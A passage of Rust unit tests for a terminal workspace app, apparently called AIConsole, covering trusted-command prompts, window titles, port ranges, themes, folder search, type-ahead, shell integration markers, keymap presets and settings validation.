            [{"type":"terminal","command":"npm run dev"}]}}}}]}"#;
        let loaded = crate::settings::Loaded::from_text(file);
        assert!(trust_words(Path::new("x"), &loaded.commands[0]).contains("npm run dev"));
    }

    #[test]
    fn titles_ports_and_themes() {
        assert_eq!(
            title_from("{workspace} - {app}", "Atlas", "p", "f"),
            "Atlas - AIConsole"
        );
        assert_eq!(title_from("", "Atlas", "p", "f"), "AIConsole");
        assert_eq!(
            title_from("{pane} in {folder}", "w", "Claude", "src"),
            "Claude in src"
        );

        assert_eq!(port_slice(9100, 10, 0), Some((9100, 9109)));
        assert_eq!(port_slice(9100, 10, 2), Some((9120, 9129)));
        assert_eq!(port_slice(0, 10, 0), None);
        assert_eq!(port_slice(65000, 600, 1), None);

        assert_eq!(theme_base("system", Some(true), "dark"), "light");
        assert_eq!(theme_base("system", None, "light"), "dark");
        assert_eq!(theme_base("light", Some(false), "dark"), "light");
        assert_eq!(theme_base("", Some(true), "dark"), "dark");
    }

    #[test]
    fn a_trusted_file_is_trusted_only_as_it_was() {
        assert_ne!(hash("a"), hash("b"));
        assert_eq!(hash("same"), hash("same"));
    }

    #[test]
    fn folders_are_searched_for_text() {
        let dir = std::env::temp_dir().join(format!("aic-find-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::create_dir_all(dir.join(".git")).unwrap();
        std::fs::create_dir_all(dir.join("target")).unwrap();
        std::fs::write(
            dir.join("src").join("a.rs"),
            "fn one() {}\n// Needle here\nfn two() {}",
        )
        .unwrap();
        std::fs::write(dir.join(".git").join("b"), "needle hidden").unwrap();
        std::fs::write(dir.join("target").join("c"), "needle built").unwrap();
        std::fs::write(dir.join("bin.dat"), b"needle\0binary").unwrap();

        let hits = search_folder(&dir, "NEEDLE", 10, Duration::from_secs(2));
        assert_eq!(hits.len(), 1, "{hits:?}");
        assert_eq!((hits[0].line, hits[0].text.as_str()), (2, "// Needle here"));
        assert!(search_folder(&dir, "", 10, Duration::from_secs(2)).is_empty());
        assert_eq!(
            search_folder(&dir, "fn", 1, Duration::from_secs(2)).len(),
            1
        );
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn typing_ahead_follows_the_keys() {
        let mut ahead = Ahead::default();
        let key = |text: &str| gpui::Keystroke::parse(text).unwrap();
        let typed = |ahead: &mut Ahead, c: char| {
            let mut stroke = key(&c.to_string());
            stroke.key_char = Some(c.to_string());
            ahead.typed(1, &stroke);
        };
        typed(&mut ahead, 'l');
        typed(&mut ahead, 's');
        assert_eq!(ahead.get(1), Some("ls"));
        ahead.typed(1, &key("backspace"));
        assert_eq!(ahead.get(1), Some("l"));
        ahead.typed(1, &key("enter"));
        assert_eq!(ahead.get(1), None);
        typed(&mut ahead, 'x');
        ahead.typed(1, &key("ctrl-c"));
        assert_eq!(ahead.get(1), None);
    }

    #[test]
    fn the_integration_script_marks_prompts_and_folders() {
        for need in ["133;A", "133;B", "133;D", "]7;", "AICONSOLE_HISTORY"] {
            assert!(INTEGRATION.contains(need), "{need}");
        }
        let file = history_file(Path::new("C:\\h"), "Atlas 2/x");
        assert_eq!(
            file,
            Path::new("C:\\h").join("history").join("Atlas 2_x.txt")
        );
    }

    #[test]
    fn keymap_presets_name_real_actions() {
        for preset in ["tmux", "vscode"] {
            for (name, keys) in keymap_preset(preset) {
                let found = crate::ACTIONS
                    .iter()
                    .any(|(_, title, _)| crate::settings::action_id(title) == *name);
                assert!(found, "{preset}: no action named {name}");
                assert!(
                    gpui::Keystroke::parse(keys.split(' ').next().unwrap()).is_ok(),
                    "{keys}"
                );
            }
        }
        assert!(keymap_preset("default").is_empty());
    }

    // Second mutation pass.

    #[test]
    fn the_text_box_submit_key_reads_both_ways() {
        let (set, problems) = read(json!({"textBox": {"submit": "enter"}}));
        assert!(set.box_enter_sends && problems.is_empty());
        let (set, problems) = read(json!({"textBox": {"submit": "ctrl-enter"}}));
        assert!(!set.box_enter_sends && problems.is_empty());
        let (set, problems) = read(json!({"textBox": {"submit": "shift-enter"}}));
        assert!(set.box_enter_sends, "a wrong word keeps the default");
        assert_eq!(problems.len(), 1);
    }

    #[test]
    fn the_integration_files_sit_in_the_settings_folder() {
        let path = integration_path();
        assert!(path.starts_with(crate::settings_folder()), "{path:?}");
        assert!(path.extension().is_some(), "{path:?}");
    }

    #[test]
    fn the_first_port_may_be_zero_or_a_high_number_and_nothing_between() {
        for (base, kept) in [
            (0, true),
            (1024, true),
            (65000, true),
            (1023, false),
            (65001, false),
        ] {
            let (set, problems) = read(json!({"ports": {"base": base}}));
            assert_eq!(
                set.port_base == base as u16 && problems.is_empty(),
                kept,
                "{base}"
            );
            assert_eq!(problems.is_empty(), kept, "{base}");
        }
    }
}
